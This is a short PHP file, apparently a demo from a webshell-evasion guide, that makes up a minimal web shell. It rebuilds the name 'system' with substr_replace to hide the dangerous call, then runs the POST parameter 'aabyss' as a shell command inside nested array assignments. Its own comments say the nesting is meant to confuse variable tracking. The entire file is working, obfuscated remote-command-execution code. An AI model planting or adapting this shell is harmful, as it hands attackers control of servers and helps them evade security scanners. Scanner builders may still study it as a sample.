<?php
// Demo for Guide 6.2 Two-Dimensional Array | 手册 6.2 二维数组绕过
// 多层数组嵌套赋值，干扰变量追踪
// 用法 Usage: POST aabyss=<command>
$f = substr_replace("systxx","em",4);          // system（高危函数）
$z = array($arrayName = ($arrayName = ($arrayName = array('a' => $f($_POST['aabyss'])))));
var_dump($z);
